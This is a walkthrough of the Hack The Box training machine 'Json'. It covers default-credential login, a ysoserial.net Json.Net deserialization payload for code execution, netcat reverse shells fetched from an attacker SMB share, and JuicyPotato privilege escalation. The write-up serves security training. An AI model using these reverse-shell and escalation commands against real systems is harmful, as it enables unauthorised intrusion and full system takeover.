---
layout: single
title: "HTB: Json"
tags: ["Hack The Box"]
archive_note: "Original notes from an authorised training lab. Tool versions and challenge environments may have changed."
---
My writeup of Json, a medium-difficulty Windows machine on Hack The Box.

## Overview
  This is a writeup of the Hack The Box machine Json.
  OS : Windows
  IP : 10.10.10.158
  Difficulty : Medium

## Information Gathering
  Running nmap on the target we can see various ports open.

  ![](/assets/images/HTBJson/JsonNmap.PNG)

## Getting User
  Starting on the website we are brought to a login page where we can try the default credentials admin:admin to gain entry.

  ![](/assets/images/HTBJson/JsonLogin.PNG)

  Intercepting this login request with burpsuite we can see that we find the cookie and bearer values are Base64 encoded strings.

  ![](/assets/images/HTBJson/JsonJSON.PNG)

  We can see that editing the bearer value outputs a different response so we can then use the ysoserial.net tool for getting RCE.
  I first tested that I could ping myself by using the command

  ```
  .\ysoserial.exe -f Json.Net -g ObjectDataProvider -o base64 -c "ping -n 2 10.10.14.27"
  ```

  This returned successfully, so I could then proceed to use it to get back an actual shell by setting up an smb server so that I could access nc.exe.

  ```
  python3 smbserver.py smb /root/Desktop/Json/smb
  ```

  In the ysoserial payload I then used a netcat command and listened for the response on my host system.

  ```
  \\10.10.14.28\smb\nc.exe 10.10.14.28 4444 -e cmd.exe
  ```

  We now have user and can navigate to the desktop directory to access user.txt.

## Getting Root

  Running the command ```whoami /priv``` showed us that SeImpersonatePriviledge is enabled.

  ![](/assets/images/HTBJson/JsonWhoami.PNG)

  We can therefore try the juicypotato executable for privilege escalation.

  I stated by creating a rev.bat file with my reverse shell.

  ```
  c:\Users\userpool\AppData\Local\Temp> echo \\10.10.14.28\smb\nc.exe -e cmd.exe 10.10.14.28 1340 > rev.bat
  ```

  Then I put the JuicyPotato.exe onto the same smb server I have running from user I could execute the command.

  ```
  \\10.10.14.28\smb\JuicyPotato.exe -l 1337 -p C:\Users\userpool\Appdata\Local\Temp\rev.bat -t * -c {e60687f7-01a1-40aa-86ac-db1cbf673334}
  ```

  All that then had to be done was to listen for the shell on my host system and find the root flag in the Desktop directory.
